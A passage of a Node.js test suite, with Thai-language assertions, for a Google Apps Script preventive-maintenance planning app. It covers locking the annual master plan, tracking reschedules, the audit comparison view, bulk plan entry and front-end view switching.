  assert.strictEqual(pv.adopt, 2, "รับรอง 2 ครั้ง: PM-1 กับสาย PM-2→PM-3 (ต้นสายและชดเชยนับเป็นครั้งเดียว)");
  assert.strictEqual(pv.add, 6, "M1 ที่ยังขาด 3 ครั้ง + M2 อีก 3 ครั้ง");
  assert.strictEqual(pv.count, 8, "8 ครั้งในปี (ไม่ใช่ 9 แถว)");
  assert.strictEqual(pv.skipped.length, 3, "รอบสั้น · เครื่องไม่ตรงทะเบียน · ไม่มีรอบ ต้องบอกเป็นรายการ ไม่หายเงียบ");
  assert.ok(pv.skipped.some((s) => /รอบ 3 วัน/.test(s)) && pv.skipped.some((s) => /ไม่ตรงทะเบียน/.test(s)) && pv.skipped.some((s) => /ยังไม่ได้ใส่รอบ/.test(s)));
  assert.strictEqual(cal.data.length, 5, "ดูตัวอย่างห้ามเขียนอะไร");
  assert.strictEqual(ms.data.length, 1, "ดูตัวอย่างห้ามล็อก");
  assert.throws(() => gas.apiPmMasterPreview("tech", 2027), /ไม่มีสิทธิ์/);
  assert.throws(() => gas.apiPmMasterPreview("lead", 1999), /ปีไม่ถูกต้อง/);

  // ── 2) ล็อก: ผู้จัดการเท่านั้น ──
  assert.throws(() => gas.apiPmMasterLock("lead", 2027), /ไม่มีสิทธิ์/, "หัวหน้างานล็อกแผนแม่บทไม่ได้");
  assert.strictEqual(ms.data.length, 1);
  const lk = gas.apiPmMasterLock("boss", 2027);
  assert.strictEqual(lk.count, 8);
  assert.strictEqual(lk.added, 6);
  assert.strictEqual(cal.calls.append, 1, "เพิ่มแถวใหม่รวมก้อนเดียว");
  assert.strictEqual(cal.calls.setCol, 2, "รับรองของเดิมเขียนทีละคอลัมน์ (วันแม่บท + ความถี่) รวดเดียว ไม่ใช่ทีละแถว");
  assert.strictEqual(day(cell("PM-1", "วันที่ตามแผนแม่บท")), "2027-03-30");
  assert.strictEqual(day(cell("PM-2", "วันที่ตามแผนแม่บท")), "2027-02-01");
  assert.strictEqual(day(cell("PM-3", "วันที่ตามแผนแม่บท")), "2027-02-01", "ครั้งชดเชยต้องได้วันแม่บทเป็นวันเดิมต้นสาย ไม่ใช่วันที่เลื่อนมา");
  assert.strictEqual(cell("PM-4", "วันที่ตามแผนแม่บท"), "", "ครั้งของปีก่อนห้ามถูกรับรองเข้าแผนปีนี้");
  const m1 = cal.data.slice(1).filter((r) => r[at("เครื่องจักร")] === "M1" && r[at("วันที่ตามแผนแม่บท")]).map((r) => day(r[at("วันที่ตามแผนแม่บท")])).sort();
  assert.deepStrictEqual(m1, ["2027-03-30", "2027-06-28", "2027-09-26", "2027-12-25"], "รอบ 90 วันนับต่อจากครั้งล่าสุดก่อนต้นปี ไม่ซ้ำกับของเดิม");
  const m2 = cal.data.slice(1).filter((r) => r[at("เครื่องจักร")] === "M2" && r[at("สถานะ")] === "วางแผนไว้").map((r) => day(r[at("วันที่ตามแผนแม่บท")])).sort();
  assert.deepStrictEqual(m2, ["2027-02-01", "2027-05-12", "2027-08-20", "2027-11-28"], "สายที่เลื่อนแล้วไม่ถูกกางซ้ำที่วันเดิม");
  const ids = cal.data.slice(1).map((r) => r[at("รหัส")]);
  assert.strictEqual(new Set(ids).size, ids.length, "รหัส PM ห้ามซ้ำ");
  assert.deepStrictEqual(ms.data[1].slice(0, 1).concat(ms.data[1][2], ms.data[1][3]), [2027, "ผู้จัดการบี", 8], "ต้องมีแถวบันทึกการล็อก ใครล็อก กี่ครั้ง");
  assert.ok(audits.some((a) => /ล็อกแผนแม่บท PM ปี 2027/.test(a)), "ต้องลง Audit");
  assert.throws(() => gas.apiPmMasterLock("boss", 2027), /ล็อกไปแล้ว/, "ล็อกซ้ำไม่ได้ — แผนแม่บทมีชุดเดียว");
  assert.strictEqual(gas.apiPmMasterPreview("lead", 2027).locked.by, "ผู้จัดการบี");

  // ── 3) ล็อกพัง (ไม่มีรายการ) ต้องไม่ทิ้งปีที่ "ล็อกแล้วแต่ว่าง" ──
  setup([]);
  planRows = [plan("M3", "เช็คชีต", 3)];
  assert.throws(() => gas.apiPmMasterLock("boss", 2028), /ไม่มีรายการ/);
  assert.strictEqual(ms.data.length, 1, "ไม่มีข้อมูลให้ล็อก → ห้ามบันทึกว่าล็อก");

  // ── 4) เลื่อนแล้ววันแม่บทต้องไม่ขยับ (เลื่อนซ้อนสองครั้งก็ไม่เปลี่ยน) ──
  setup(seed());
  planRows = [plan("M1", "ตรวจเกียร์", 90, "2026-10-01"), plan("M2", "ล้างฟิลเตอร์", 100)];
  gas.apiPmMasterLock("boss", 2027);
  const lastPlanned = (m) => cal.data.slice(1).filter((r) => r[at("เครื่องจักร")] === m && r[at("สถานะ")] === "วางแผนไว้" && day(r[at("วันที่ตามแผนแม่บท")]) === "2027-03-30")[0][at("รหัส")];
  const id1 = lastPlanned("M1");
  const mv1 = gas.apiPmReschedule("boss", id1, "2027-04-10", "รอไลน์ว่าง");
  assert.strictEqual(day(cell(mv1.newId, "วันที่ตามแผนแม่บท")), "2027-03-30", "ครั้งชดเชยสืบวันแม่บทมาจากแถวเดิม");
  assert.strictEqual(day(cell(id1, "วันที่ตามแผนแม่บท")), "2027-03-30", "แถวเดิมที่ปิดเป็น 'เลื่อน' ต้องไม่ถูกแตะ");
  assert.strictEqual(cell(mv1.newId, "ชั่วโมงที่วางแผน"), 4, "ครั้งชดเชยต้องได้ชั่วโมงที่วางแผนเดิมมาด้วย ไม่งั้นชั่วโมงของเดือนใหม่หาย");
  assert.strictEqual(cell(mv1.newId, "ประเภทงาน"), "PM ตามรอบ");
  const mv2 = gas.apiPmReschedule("boss", mv1.newId, "2027-04-20", "รออะไหล่");
  assert.strictEqual(day(cell(mv2.newId, "วันที่ตามแผนแม่บท")), "2027-03-30", "เลื่อนซ้ำกี่ครั้งก็ยังชี้วันแม่บทเดิม");

  // ── 5) หน้าของออดิท: เทียบแผนแม่บทกับที่เกิดขึ้นจริง รายครั้ง ──
  const rid = (m, d) => cal.data.slice(1).filter((r) => r[at("เครื่องจักร")] === m && day(r[at("วันที่ตามแผนแม่บท")]) === d && r[at("สถานะ")] !== "เลื่อน")[0][at("รหัส")];
  const setCell = (id, h, v) => { cal.data.find((x, i) => i > 0 && x[at("รหัส")] === id)[at(h)] = v; };
  setCell(rid("M1", "2027-06-28"), "สถานะ", "เสร็จแล้ว"); setCell(rid("M1", "2027-06-28"), "วันที่ทำจริง", D("2027-06-27"));   // ทำก่อนแผน
  setCell(rid("M1", "2027-09-26"), "สถานะ", "เสร็จแล้ว"); setCell(rid("M1", "2027-09-26"), "วันที่ทำจริง", D("2027-10-02"));   // ทำช้ากว่าแผน
  setCell(rid("M1", "2027-12-25"), "สถานะ", "ยกเลิก"); setCell(rid("M1", "2027-12-25"), "เหตุผลที่เลื่อน", "เครื่องเลิกใช้ (ยกเลิกโดย ช่างชล)");
  cal.data.push(row({ "รหัส": "PM-900", "เครื่องจักร": "M5", "งาน PM": "งานใหม่กลางปี", "วันที่วางแผน": D("2027-05-05"), "สถานะ": "วางแผนไว้", "ชั่วโมงที่วางแผน": 2 }));   // เกิดหลังล็อก ไม่มีวันแม่บท

  const au = gas.apiPmMaster("lead", 2027);
  assert.strictEqual(au.items.length, 8, "ทุกครั้งในแผนแม่บทต้องอยู่ครบ ไม่ว่าจะเลื่อน/ยกเลิก/ทำแล้ว");
  const it = (m, d) => au.items.find((x) => x.machine === m && x.master === d);
  assert.strictEqual(it("M1", "2027-03-30").moves, 2, "เลื่อน 2 ครั้ง");
  assert.strictEqual(it("M1", "2027-03-30").planned, "2027-04-20", "วันปัจจุบันของครั้งนั้น");
  assert.strictEqual(it("M1", "2027-03-30").shift, 21, "เลื่อนไปจากแผนแม่บท 21 วัน");
  assert.deepStrictEqual(Array.from(it("M1", "2027-03-30").reasons), ["รอไลน์ว่าง", "รออะไหล่"], "เหตุผลของทุกครั้งที่เลื่อนต้องมาครบ");
  assert.strictEqual(it("M2", "2027-02-01").moves, 1);
  assert.strictEqual(it("M2", "2027-02-01").planned, "2027-02-08");
  assert.strictEqual(it("M1", "2027-12-25").status, "ยกเลิก");
  assert.ok(/เครื่องเลิกใช้/.test(it("M1", "2027-12-25").reasons[0]), "ยกเลิกต้องโชว์เหตุผลในแผนแม่บท");
  assert.strictEqual(au.extra.length, 1, "งานที่เกิดหลังล็อกต้องแยกโชว์ว่า 'นอกแผนแม่บท'");
  assert.strictEqual(au.extra[0].id, "PM-900");
  const sm = au.summary;
  assert.strictEqual(sm.total, 8); assert.strictEqual(sm.cancelled, 1); assert.strictEqual(sm.active, 7);
  assert.strictEqual(sm.done, 2); assert.strictEqual(sm.onMaster, 1, "ทำก่อน/ตรงวันแม่บทเท่านั้นที่นับ — ช้ากว่านับไม่ได้");
  assert.strictEqual(sm.shifted, 2, "ครั้งที่เคยเลื่อน (M1 มี.ค. และ M2 ก.พ.)");
  assert.strictEqual(sm.rate, 14); assert.strictEqual(sm.doneRate, 29);
  assert.strictEqual(sm.extra, 1);
  assert.deepStrictEqual(Array.from(au.lockedYears), ["2027"]);
  cal.data.push(row({ "รหัส": "PM-950", "เครื่องจักร": "M6", "งาน PM": "ปีหน้า", "วันที่วางแผน": D("2028-02-02"), "สถานะ": "วางแผนไว้" }));   // ปฏิทินกางล่วงหน้าไปถึงปีหน้าแล้ว แต่ยังไม่ล็อก
  const un = gas.apiPmMaster("lead", 2028);
  assert.deepStrictEqual([un.items.length, un.locked, un.extra.length], [0, null, 0], "ปีที่ยังไม่ล็อกไม่มีแผนแม่บท และไม่เอางานนอกแผนมาปน");
  assert.throws(() => gas.apiPmMaster("tv", 2027, true), /TV/, "จอ TV ไม่ใช่หน้าของออดิท");
  const readCall = /function apiPmMaster\(token, year\) \{\s*var viewer = requireAuth_\(token, undefined, true\)/.test(fs.readFileSync("gas/Code.gs", "utf8"));
  assert.ok(readCall, "หน้าออดิทต้องเปิดให้ DCC อ่านอย่างเดียวได้ (readOnlyOk)");

  // ── 6) แผนแม่บทที่ล็อกแล้วห้ามถูกลบ ไม่ว่าทางไหน ──
  const kept = { n: 0 };
  const before = cal.data.length;
  gas.pmLockedYears_ = () => ({ "2027": { at: "", by: "", count: 9, hours: 0 } });
  cal.data.push(row({ "รหัส": "PM-901", "เครื่องจักร": "M1", "งาน PM": "ตรวจเกียร์", "วันที่วางแผน": D("2027-11-01"), "สถานะ": "วางแผนไว้" }));   // นอกแม่บท ลบได้
  const dropped = gas.pmDropFuture_("M1", "ตรวจเกียร์", false, kept);
  assert.strictEqual(dropped, 1, "ลบได้เฉพาะครั้งนอกแผนแม่บท");
  assert.ok(kept.n >= 1, "ครั้งในแผนแม่บทที่ข้ามไปต้องนับคืนให้หน้าจอบอก");
  assert.ok(["2027-04-20"].every((d) => cal.data.some((r) => r[at("เครื่องจักร")] === "M1" && day(r[at("วันที่วางแผน")]) === d)), "ครั้งในแผนแม่บทต้องอยู่ครบ");
  assert.strictEqual(cal.data.length, before, "(เพิ่ม 1 ลบ 1)");
  assert.throws(() => { gas.pmLockedYears_ = () => { throw new Error("อ่านชีตล็อกไม่ได้"); }; gas.pmDropFuture_("M1", "ตรวจเกียร์", false); }, /อ่านชีตล็อกไม่ได้/, "อ่านสถานะล็อกพัง = ต้องหยุด ห้ามเดาว่าไม่มีล็อกแล้วลบ");
  assert.strictEqual(cal.data.length, before, "อ่านล็อกพังแล้วต้องไม่ลบอะไรเลย");
  // ล้างงานซ้อนวันก็ต้องข้ามแถวแม่บท
  gas.pmLockedYears_ = () => ({ "2027": { at: "", by: "", count: 9, hours: 0 } });
  planRows = [plan("M9", "ซ้อน", 30)];
  cal.data.push(row({ "รหัส": "PM-910", "เครื่องจักร": "M9", "งาน PM": "ซ้อน", "วันที่วางแผน": D("2027-07-01"), "สถานะ": "วางแผนไว้", "วันที่ตามแผนแม่บท": D("2027-07-01") }));
  cal.data.push(row({ "รหัส": "PM-911", "เครื่องจักร": "M9", "งาน PM": "ซ้อน", "วันที่วางแผน": D("2027-07-02"), "สถานะ": "วางแผนไว้", "วันที่ตามแผนแม่บท": D("2027-07-02") }));
  assert.strictEqual(gas.apiPmCleanOverlap("lead", false).dropped, 0, "สองครั้งที่อยู่ในแผนแม่บทห่างกันวันเดียวก็ไม่ใช่ของซ้ำ");

  // ── สายเลื่อนหลายทอด ก่อนมีคอลัมน์แม่บท: ต้องย้อนไปถึงวันต้นสาย ไม่ใช่แค่ทอดเดียว ──
  gas.pmLockedYears_ = () => ({});
  const chain = (id, d, st, from) => row({ "รหัส": id, "เครื่องจักร": "M7", "งาน PM": "สายยาว", "วันที่วางแผน": D(d), "สถานะ": st, "ชดเชยจากวันที่": from ? D(from) : "", "ชั่วโมงที่วางแผน": 4 });
  setup([chain("PM-A", "2027-07-01", "เลื่อน"), chain("PM-B", "2027-07-08", "เลื่อน", "2027-07-01"), chain("PM-C", "2027-07-15", "วางแผนไว้", "2027-07-08")]);
  planRows = [];
  const bc = gas.pmMasterBuild_(2027);
  assert.deepStrictEqual(J2(bc.adopt.map((x) => x.d)), ["2027-07-01", "2027-07-01", "2027-07-01"], "เลื่อนสองทอด วันแม่บทต้องเป็นวันต้นสาย");
  assert.strictEqual(bc.count, 1, "สายเดียว = 1 ครั้ง");
  assert.strictEqual(bc.hours, 4, "ชั่วโมงนับจากแถวที่ยังมีชีวิตแถวเดียว ไม่ซ้ำตามจำนวนทอด");
  // สายที่วนอ้างกันเอง (ข้อมูลเสีย) ต้องไม่ค้าง
  setup([chain("PM-X", "2027-08-01", "วางแผนไว้", "2027-08-08"), chain("PM-Y", "2027-08-08", "วางแผนไว้", "2027-08-01")]);
  assert.strictEqual(gas.pmMasterBuild_(2027).adopt.length, 2, "สายวนต้องจบได้");
}

/* ═══ เพิ่มแผน PM ทีละหลายแถว ═══ */
{
  const gas = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), gas);
  const HEAD = gas.PMPLAN_HEAD;
  const rowOf = (o) => HEAD.map((h) => (o[h] !== undefined ? o[h] : ""));
  let data, appends, audits;
  const sheet = {
    getLastRow: () => data.length,
    getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
    getRange: (r, c, nr, nc) => ({ setValues(vs) { if (r === data.length + 1) appends++; vs.forEach((row, i) => { data[r - 1 + i] = row.slice(); }); } }),
  };
  const USERS = { tech: { name: "ช่าง", role: "TECH" }, lead: { name: "หัวหน้าเอ", role: "LEAD" } };
  Object.assign(gas, {
    canonical_: (v) => String(v || "").trim(), SpreadsheetApp: { flush: () => {} },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
    sheet_: () => sheet, writeAudit_: (a, t) => audits.push(a + " | " + t),
    assertKnownMachine_: (m) => { if (String(m).trim() === "ผี") throw new Error("ไม่พบเครื่อง ผี"); return String(m).trim(); },
    requireAuth_: (tk, min) => { const u = USERS[tk]; if (min && (gas.RANK[u.role] || 0) < (gas.RANK[min] || 0)) throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้"); return u; },
  });
  const fresh = () => { appends = 0; audits = []; data = [HEAD.slice(), rowOf({ "เครื่องจักร": "E1", "งาน PM": "ตรวจเกียร์", "รอบ (วัน)": 90, "ทำครั้งล่าสุด": new Date(2026, 9, 1), "ผู้รับผิดชอบ": "เดิม", "ใช้งาน": "ใช่", "ประเภทงาน": "PM ตามรอบ", "ชั่วโมงที่วางแผน": 4, "หัวข้อตรวจ": "เช็คน้ำมัน | MIN-MAX" })]; };
  const col = (h) => HEAD.indexOf(h);

  fresh();
  const rows = [
    { machine: "E2", task: "ตรวจเกียร์", cycle: 90, hours: 4, owner: "ช่างชล", checklist: "เช็คน้ำมัน | MIN-MAX" },
    { machine: "E2", task: "อัดจาระบี", cycle: 30, hours: 1, kind: "งานมโน" },
    { machine: "ผี", task: "ไม่มีเครื่อง", cycle: 30 },
    { machine: "E2", task: "", cycle: 30 },
    { machine: "E2", task: "รอบศูนย์", cycle: 0 },
    { machine: "E2", task: " อัดจาระบี ", cycle: 30 },        // ซ้ำกับแถว 2 (ตัดช่องว่างแล้วเท่ากัน)
  ];
  assert.throws(() => gas.apiPmSavePlans("tech", rows), /ไม่มีสิทธิ์/);
  assert.throws(() => gas.apiPmSavePlans("lead", []), /ไม่มีรายการ/);
  assert.throws(() => gas.apiPmSavePlans("lead", Array(301).fill(rows[0])), /ไม่เกิน 300/);
  const r1 = gas.apiPmSavePlans("lead", rows);
  assert.strictEqual(r1.added, 2, "แถวที่ถูกต้อง 2 แถวเข้า");
  assert.deepStrictEqual(Array.from(r1.errors, (e) => e.row), [3, 4, 5, 6], "แถวผิดต้องบอกเลขแถวของผู้ใช้ (นับจาก 1) ไม่ล้มทั้งก้อน");
  assert.ok(/ไม่พบเครื่อง/.test(r1.errors[0].message) && /ชื่องาน/.test(r1.errors[1].message) && /รอบ/.test(r1.errors[2].message) && /ซ้ำ/.test(r1.errors[3].message));
  assert.strictEqual(appends, 1, "เขียนต่อท้ายก้อนเดียว ไม่ใช่ทีละแถว");
  assert.strictEqual(data.length, 4);
  assert.strictEqual(data[3][col("ประเภทงาน")], "PM ตามรอบ", "ประเภทมั่ว → ค่าตั้งต้น");
  assert.strictEqual(data[2][col("หัวข้อตรวจ")], "เช็คน้ำมัน | MIN-MAX");
  assert.strictEqual(data[2][col("ใช้งาน")], "ใช่");
  assert.strictEqual(audits.length, 1, "Audit สรุปครั้งเดียว ไม่ใช่รายแถว");

  // คัดลอกชุดงาน (onlyNew): ของเดิมต้องไม่ถูกทับ ไม่ว่าค่าที่ส่งมาจะต่างแค่ไหน
  fresh();
  const cp = gas.apiPmSavePlans("lead", [{ machine: "E1", task: "ตรวจเกียร์", cycle: 7, owner: "ใหม่" }, { machine: "E1", task: "งานใหม่", cycle: 60 }], true);
  assert.deepStrictEqual([cp.added, cp.skipped, cp.updated], [1, 1, 0]);
  assert.strictEqual(data[1][col("รอบ (วัน)")], 90, "onlyNew ห้ามแก้ของเดิม");
  assert.strictEqual(data[1][col("ผู้รับผิดชอบ")], "เดิม");

  // วางทับ (ไม่ onlyNew): แก้ของเดิม แต่ "ทำครั้งล่าสุด" ที่ไม่ได้ส่งมาต้องไม่ถูกล้าง
  fresh();
  const up = gas.apiPmSavePlans("lead", [{ machine: "E1", task: "ตรวจเกียร์", cycle: 45, owner: "ช่างใหม่" }]);
  assert.deepStrictEqual([up.added, up.updated], [0, 1]);
  assert.strictEqual(data[1][col("รอบ (วัน)")], 45);
  assert.strictEqual(data[1][col("ผู้รับผิดชอบ")], "ช่างใหม่");
  assert.ok(data[1][col("ทำครั้งล่าสุด")] instanceof Date || Object.prototype.toString.call(data[1][col("ทำครั้งล่าสุด")]) === "[object Date]", "ทำครั้งล่าสุดต้องไม่ถูกล้าง");
  // ทางเดี่ยวเดิมยังทำงานเหมือนเดิม
  fresh();
  assert.strictEqual(gas.apiPmSavePlan("lead", { machine: "E1", task: "ตรวจเกียร์", cycle: 60 }).updated, true);
  assert.strictEqual(data[1][col("รอบ (วัน)")], 60);
  assert.strictEqual(Object.prototype.toString.call(data[1][col("ทำครั้งล่าสุด")]), "[object Date]");
  assert.strictEqual(gas.apiPmSavePlan("lead", { machine: "E9", task: "ใหม่", cycle: 10 }).updated, false);
}


/* ═══ แผนแม่บท PM ฝั่งหน้าเว็บ — สลับมุมมอง · ตารางเทียบจริง · กันคำตอบเก่าทับ · วาง/คัดลอกแผนหลายแถว ═══ */
PENDING.push((async () => {
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  ["pmViewCal", "pmViewMaster", "pmCalView", "pmMasterView", "pmMYear", "pmMLock", "pmMMachine", "pmMFilter", "pmMBuildBtn", "pmMCopyBtn", "pmMEmpty", "pmMStats", "pmMTablePanel", "pmMBody", "pmMExtraPanel", "pmMExtra",
   "pmMBuildModal", "pmMBuildBody", "pmMBuildGo", "pmMBuildMsg", "pmBulkModal", "ppBulkBtn", "pbFrom", "pbFilter", "pbTargets", "pbCopyInfo", "pbCopyGo", "pbPaste", "pbPreview", "pbPasteGo", "pbMsg", "pbClose"]
    .forEach((id) => assert.strictEqual(idx.split(`id="${id}"`).length, 2, id + " ต้องมีหนึ่งตัว"));
  assert.ok(/id="pmCalView"[\s\S]*id="scopeBarPm"[\s\S]*id="pmListBody"[\s\S]*<\/div>\s*<!-- ── แผนแม่บทประจำปี/.test(idx), "ปฏิทินเดิมทั้งก้อนต้องอยู่ใน #pmCalView เพื่อซ่อนตอนดูแผนแม่บท");
  assert.ok(app.includes('gsAuth("apiPmMaster", y)') && app.includes('gsAuth("apiPmMasterPreview", y)') && app.includes('gsAuth("apiPmMasterLock", y)') && app.includes('gsAuth("apiPmSavePlans", rows, true)'), "เรียก api ผ่าน gsAuth (ส่ง token)");
  assert.ok(/function openPmTab\(\)[\s\S]*await loadPmCalendar\(\);\s*if \(pmView === "master"\) loadPmMaster\(\);/.test(app), "เปิดแท็บ PM ค้างที่มุมมองแผนแม่บทต้องโหลดแผนแม่บทด้วย");

  const a = app.indexOf("/* ═══════════ แผนแม่บทประจำปี (มุมมองของออดิท)"), b = app.indexOf("/* ── บันทึกปฏิทินเป็น JPG ──");
  assert.ok(a > 0 && b > a, "หาบล็อกแผนแม่บทไม่เจอ");
  const mkEl = () => {
    const cls = new Set();
    return { innerHTML: "", textContent: "", value: "", disabled: false, dataset: {}, checked: [], options: [], attrs: {}, cls,
      classList: { toggle: (c, f) => { (f === undefined ? !cls.has(c) : f) ? cls.add(c) : cls.delete(c); }, add: (c) => cls.add(c), remove: (c) => cls.delete(c), contains: (c) => cls.has(c) },
      setAttribute(k, v) { this.attrs[k] = v; }, querySelectorAll() { return this.checked; } };
  };
  const els = {}, calls = [], toasts = [], copies = [];
  const ctx = {
    $: (s) => (els[s] ||= mkEl()), $$: () => [],
    esc: (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]),
    tt: (th) => th, thDay: (d) => "วัน " + d, nf: (n) => String(n), yearLabel: (y) => y + 543, ymd: (d) => d,
    statCard: (c) => `[${c.label}|${c.num}|${c.sub || ""}]`,
    pmMeta: (x) => ({ bg: "#bg", fg: "#fg" }), pmLate: (x) => false,
    isLead: () => true, pmCal: { canApprove: true, lockedYears: ["2027"] },
    MACHINES: [{ name: "Extrusion 3 - 110" }, { name: "Cut-Slot 1" }, { name: "CS02" }, { name: "CS03" }],
    pmPlanRows: [],
    openCopyBox: (t, x) => copies.push([t, x]), toast: (m, ok) => toasts.push([m, ok]), confirm: () => true,
    busyBtn: () => () => {}, closePmPlan: () => {}, loadPmCalendar: () => {},
    gsAuth: async (...a) => { calls.push(a); return ctx._resp(...a); }, _resp: async () => ({}),
  };
  vm.createContext(ctx);
  vm.runInContext(app.slice(a, b) + "\nthis.api = { setPmView, loadPmMaster, paintPmMaster, pmMRows, copyPmMaster, openPmMBuild, lockPmMaster, pmMasterTag, parsePmPaste, paintPbPreview, copyPmPlans, savePastedPlans, syncPbCopy, paintPbTargets, setPmMMode, fmCell, fmRows, fmHtml, printPmForm, parsePmImport, pmBestMachine, readPmMImport, paintPmMImport, checkPmMImport, commitPmMImport, mpWeeks, mpStrip, mpRowHtml, paintMp, loadPmDraft, mpEdit, mpSave, mpSwitch, mpAdd, mpDel, openMpCopy, mpCopy, mpSeed, mpSeedSheet, openMpPublish, commitMpPublish, getMpd: () => mpd, getKind: () => pmMBuildKind, getMI: () => pmMI, getMode: () => pmMMode, getView: () => pmView, getM: () => pmM, setYear: (y) => { pmMYear = y; }, getRows: () => pbRows };", ctx);
  const A = ctx.api;
  const J = (x) => JSON.parse(JSON.stringify(x));
  const item = (o) => Object.assign({ id: "PM-1", machine: "M1", task: "ตรวจ", kind: "PM ตามรอบ", hours: 4, owner: "", master: "2027-03-30", due: "2027-03-31", freq: "3 เดือน", planned: "2027-03-30", actual: "", status: "วางแผนไว้", ticketId: "", moves: 0, shift: 0, reasons: [] }, o);
  const D27 = {
    year: 2027, locked: { at: "1 ม.ค. 70", by: "ผู้จัดการบี", count: 4, hours: 16 }, lockedYears: ["2027"],
    items: [
      item({ id: "PM-1", machine: "M1", task: "<b>เกียร์</b>", master: "2027-03-30", planned: "2027-04-20", moves: 2, shift: 21, reasons: ["รอไลน์ว่าง", "รออะไหล่"] }),
      item({ id: "PM-2", machine: "M1", task: "ล้าง", master: "2027-06-28", due: "2027-06-30", planned: "2027-06-28", status: "เสร็จแล้ว", actual: "2027-06-27" }),
      item({ id: "PM-3", machine: "M2", task: "ล้าง", master: "2027-09-26", due: "2027-09-30", planned: "2027-09-26", status: "เสร็จแล้ว", actual: "2027-10-02" }),
      item({ id: "PM-4", machine: "M2", task: "เช็ค", master: "2027-12-25", due: "2027-12-31", planned: "2027-12-25", status: "ยกเลิก", reasons: ["เครื่องเลิกใช้"] }),
    ],
    extra: [{ id: "PM-9", machine: "M5", task: "งานกลางปี", kind: "PM ตามรอบ", hours: 2, planned: "2027-05-05", actual: "", status: "วางแผนไว้" }],
    summary: { total: 4, active: 3, done: 2, onMaster: 1, shifted: 1, cancelled: 1, overdue: 0, hours: 12, extra: 1, rate: 33, doneRate: 67 },
  };
  const rowsOf = () => (els["#pmMBody"].innerHTML.match(/<tr>/g) || []).length;

  // ── สลับมุมมอง: ปฏิทินกับแผนแม่บทต้องไม่โชว์พร้อมกัน และโหลดแผนแม่บทเฉพาะตอนเปิดดู ──
  ctx._resp = async () => D27;
  A.setPmView("master");
  assert.strictEqual(A.getView(), "master");
  assert.ok(els["#pmCalView"].cls.has("hidden") && !els["#pmMasterView"].cls.has("hidden"), "เปิดแผนแม่บท → ซ่อนปฏิทิน");
  assert.ok(els["#pmViewMaster"].cls.has("active") && !els["#pmViewCal"].cls.has("active") && els["#pmViewMaster"].attrs["aria-pressed"] === "true");
  assert.strictEqual(calls.length, 1, "เปิดมุมมองแผนแม่บท → โหลด 1 ครั้ง");
  A.setPmView("cal");
  assert.ok(!els["#pmCalView"].cls.has("hidden") && els["#pmMasterView"].cls.has("hidden") && A.getView() === "cal");
  assert.strictEqual(calls.length, 1, "กลับปฏิทิน → ไม่ยิง api แผนแม่บท");
  A.setPmView("อะไรก็ไม่รู้");
  assert.strictEqual(A.getView(), "cal", "ค่ามั่ว → ปฏิทิน");

  // ── วาดตาราง: ล็อกแล้ว ──
  A.setYear(2027);
  A.setPmView("master");
  await new Promise((r) => setImmediate(r));
  assert.ok(els["#pmMLock"].textContent.includes("ผู้จัดการบี") && els["#pmMLock"].textContent.includes("🔒"));
  assert.strictEqual(els["#pmMYear"].textContent, "แผนแม่บทปี 2570");
  assert.strictEqual(rowsOf(), 4, "ทุกครั้งในแผนแม่บทต้องแสดง รวมที่ยกเลิก");
  assert.ok(els["#pmMBuildBtn"].cls.has("hidden"), "ล็อกแล้วไม่มีปุ่มสร้างอีก");
  assert.ok(els["#pmMEmpty"].cls.has("hidden") && !els["#pmMTablePanel"].cls.has("hidden"));
  const body = els["#pmMBody"].innerHTML;
  assert.ok(body.includes("&lt;b&gt;เกียร์&lt;/b&gt;") && !body.includes("<b>เกียร์"), "escape ข้อความจากชีต");
  assert.ok(body.includes("2 ครั้ง · +21 วัน") && body.includes("รอไลน์ว่าง · รออะไหล่"), "เลื่อนกี่ครั้ง/กี่วัน/เพราะอะไร");
  assert.ok(body.includes("ช้า 2 วัน"), "ทำเสร็จ 2 ต.ค. เทียบสิ้นสัปดาห์แม่บท (30 ก.ย.) = ช้า 2 วัน");
  assert.ok(body.includes("3 เดือน"), "คอลัมน์ความถี่");
  assert.ok(!/ช้า 1 วัน/.test(body), "ทำก่อนแผนแม่บทไม่ใช่ช้า");
  const st = els["#pmMStats"].innerHTML;
  assert.ok(st.includes("[ครั้งตามแผนแม่บท|4|") && st.includes("[ทำทันวันแม่บท|33%|") && st.includes("[เลื่อนจากแผนแม่บท|1|]") && st.includes("[งานนอกแผนแม่บท|1|"), st);
  assert.ok(!els["#pmMExtraPanel"].cls.has("hidden") && els["#pmMExtra"].innerHTML.includes("งานกลางปี"), "งานนอกแผนแม่บทแสดงแยก");

  // ── ตัวกรอง ──
  const filt = (f, m) => { ctx.$("#pmMFilter").value = f || ""; ctx.$("#pmMMachine").value = m || ""; return A.pmMRows().map((x) => x.id).join(","); };
  assert.strictEqual(filt(""), "PM-1,PM-2,PM-3,PM-4");
  assert.strictEqual(filt("moved"), "PM-1");
  assert.strictEqual(filt("done"), "PM-2,PM-3");
  assert.strictEqual(filt("late"), "PM-3", "ทำช้ากว่าแผนแม่บท = เสร็จแล้วและวันทำจริงเลยวันแม่บท");
  assert.strictEqual(filt("open"), "PM-1", "ยังไม่ทำ = ไม่นับที่เสร็จ/ยกเลิก");
  assert.strictEqual(filt("skip"), "PM-4");
  assert.strictEqual(filt("", "M2"), "PM-3,PM-4");
  assert.strictEqual(filt("done", "M2"), "PM-3", "สองตัวกรองใช้ร่วมกัน");
  filt("");

  // ── ปีที่ยังไม่ล็อก ──
  ctx._resp = async (n) => (n === "apiPmDraftGet" ? { year: 2028, rows: [], locked: null, prev: null } : { year: 2028, locked: null, lockedYears: ["2027"], items: [], extra: [], summary: {} });
  A.setYear(2028); A.setPmView("master");
  await new Promise((r) => setImmediate(r));
  assert.ok(!els["#pmMBuildBtn"].cls.has("hidden"), "หัวหน้างานเห็นปุ่มสร้างเมื่อปียังไม่ล็อก");
